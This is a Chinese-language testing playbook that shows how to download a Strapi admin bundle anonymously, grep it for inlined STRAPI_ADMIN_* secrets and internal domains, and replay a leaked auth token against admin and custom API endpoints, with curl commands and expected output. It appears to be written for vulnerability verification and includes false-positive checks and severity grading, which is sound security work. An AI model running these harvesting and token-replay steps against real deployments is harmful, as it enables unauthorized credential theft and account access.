# Strapi 管理端 bundle 内联构建期环境变量（STRAPI_ADMIN_*）

## 前置条件
- 目标 Strapi 管理端 HTTPS 可达（默认挂载在 `/admin/`）。
- 无需账号 / Cookie / Token —— 管理端 SPA 的静态资源默认公开可读。
- 本机有 TUN / fake-IP / 全局代理时 curl 一律加 `--noproxy '*'`，否则可能拿到代理拦截页而误判。
- 全程只读 GET，串行、间隔 ≥1s。

## 第 0 步 · 从 /admin/ 现取真实 bundle 名
bundle 的 hash 每次构建都会变，**必须现取，不要用本文里的旧 hash**。

```bash
curl -sk --noproxy '*' -D admin_hdr.txt -o admin_index.html \
  "https://<HOST>/admin/"

grep -oE '/admin/[A-Za-z0-9._~-]+\.js' admin_index.html | sort -u
```

预期：`/admin/runtime~main.<hash>.js` 与 `/admin/main.<hash>.js`。
若只返回 HTML 而没有 script 引用，见文末「误判与常见失败原因」。

## 第 1 步 · 匿名下载主 bundle
```bash
curl -sk --noproxy '*' --compressed \
  -D main_hdr.txt -o admin_main.js \
  "https://<HOST>/admin/main.<hash>.js"

ls -l admin_main.js
grep -i '^content-type' main_hdr.txt
```

判据：HTTP 200 + `Content-Type: text/javascript`（或 `application/javascript`）+ 体积从数百 KB 到数 MB（实测同类目标约 2,029,674 B）。
只有「200 + text/html」= SPA fallback，不是真 JS，不能作为结论。

## 第 2 步 · 提取内联的构建期变量
Strapi 管理端（webpack + DefinePlugin）会把构建机 `.env` 里的 `STRAPI_ADMIN_*` 变量按字面量直接写进 bundle。搜索时不要只搜 token，先全量列出：

```bash
# 带引号的常见形态
grep -oE 'STRAPI_ADMIN_[A-Z0-9_]+:"[^"]*"' admin_main.js | sort -u

# 兜底：未加引号 / 被压缩器改写时先定位上下文
grep -oE '.{0,80}STRAPI_ADMIN_[A-Z0-9_]+.{0,120}' admin_main.js | head -40
```

典型命中形态（同一 env 对象里）：
```
{
  ADMIN_PATH:"/admin/",
  NODE_ENV:"production",
  STRAPI_ADMIN_BACKEND_URL:"https://<HOST>",
  STRAPI_ADMIN_STRAPI_API:"https://<HOST>",
  STRAPI_ADMIN_CUSTOM_STRAPI_API:"https://strapiapi.<DOMAIN>/",
  STRAPI_ADMIN_CUSTOM_ANALYTICS_API:"https://analyticsapi.<DOMAIN>",
  STRAPI_ADMIN_STRAPI_AUTH_TOKEN:"<REDACTED 256 HEX>",
  STRAPI_ADMIN_FRONT_END_URL:"https://<FRONTEND_HOST>"
}
```

重点关注：
- `STRAPI_ADMIN_STRAPI_AUTH_TOKEN` 一类自定义鉴权密钥（本例为 256 位 hex），构建期写死、长期有效，属凭据素材；
- `*_CUSTOM_*_API` / `*_API` / `*_URL` / `*_BACKEND_URL` 泄露内部或独立部署的服务域名（strapiapi / analyticsapi / 未公开前端环境等）；
- 同文件内的插件清单可作版本指纹：自定义插件（如 analytics、org-actions、import-export）+ 第三方插件与版本（如 strapi-plugin-multi-select@1.2.3）。

## 第 3 步 · 必须做阴性对照，区分「凭据素材」与「后台接管」
该 token 不一定是 Strapi admin JWT。用三种常见 Authorization 形式各打一次 `/admin/users/me`：

```bash
TOKEN='<LEAKED_TOKEN>'
for H in "Authorization: Bearer $TOKEN" "Authorization: $TOKEN" "Authorization: Token $TOKEN"; do
  echo "== $H"
  curl -sk --noproxy '*' -o - -w '\n%{http_code} %{size_download}\n' \
    -H "$H" "https://<HOST>/admin/users/me"
done
```

判读：
- 401 / `{"data":null,"error":{"status":401,"name":"UnauthorizedError","message":"Missing or invalid credentials"}}`
  → token 不能直接当 admin 会话用，**不要写成后台接管**；按「凭据素材 + 拓扑泄露」定级（medium）。
- 200 且返回管理员对象 → 说明是可直接消费的鉴权凭据，升级为 auth-bypass / 后台接管，并立即回验数据面接口。

## 第 4 步 · 继续消费的方向
- 用泄露的 `*_CUSTOM_API` 域名构造同 token 请求（这些自定义 API 才是该 token 的真实消费方）；
- 若自定义 API 不可达，至少固证：token 长度/格式、构建期内联位置、内部域名清单、插件版本指纹；
- 同一构建 hash / 同域名后缀的其他 Strapi 部署通常复用同一套构建配置，可横向比对。

## 误判与常见失败原因
1. 把 `/admin/<任意路径>` 返回的 200 + HTML 当 JS —— 必须校验 Content-Type 与体积。
2. 使用了过期 hash —— 每次从 `/admin/` 页面重新提取。
3. 只 grep `token` 关键字，漏掉未加引号或键名不同的 DefinePlugin 输出 —— 先全量 `STRAPI_ADMIN_`。
4. 本地代理 / TUN 改写了响应 —— 加 `--noproxy '*'`，必要时先做负控（不可达地址应超时）。
5. 直接把内联 token 当 admin JWT 宣称为「后台接管」—— 必须过第 3 步阴性对照。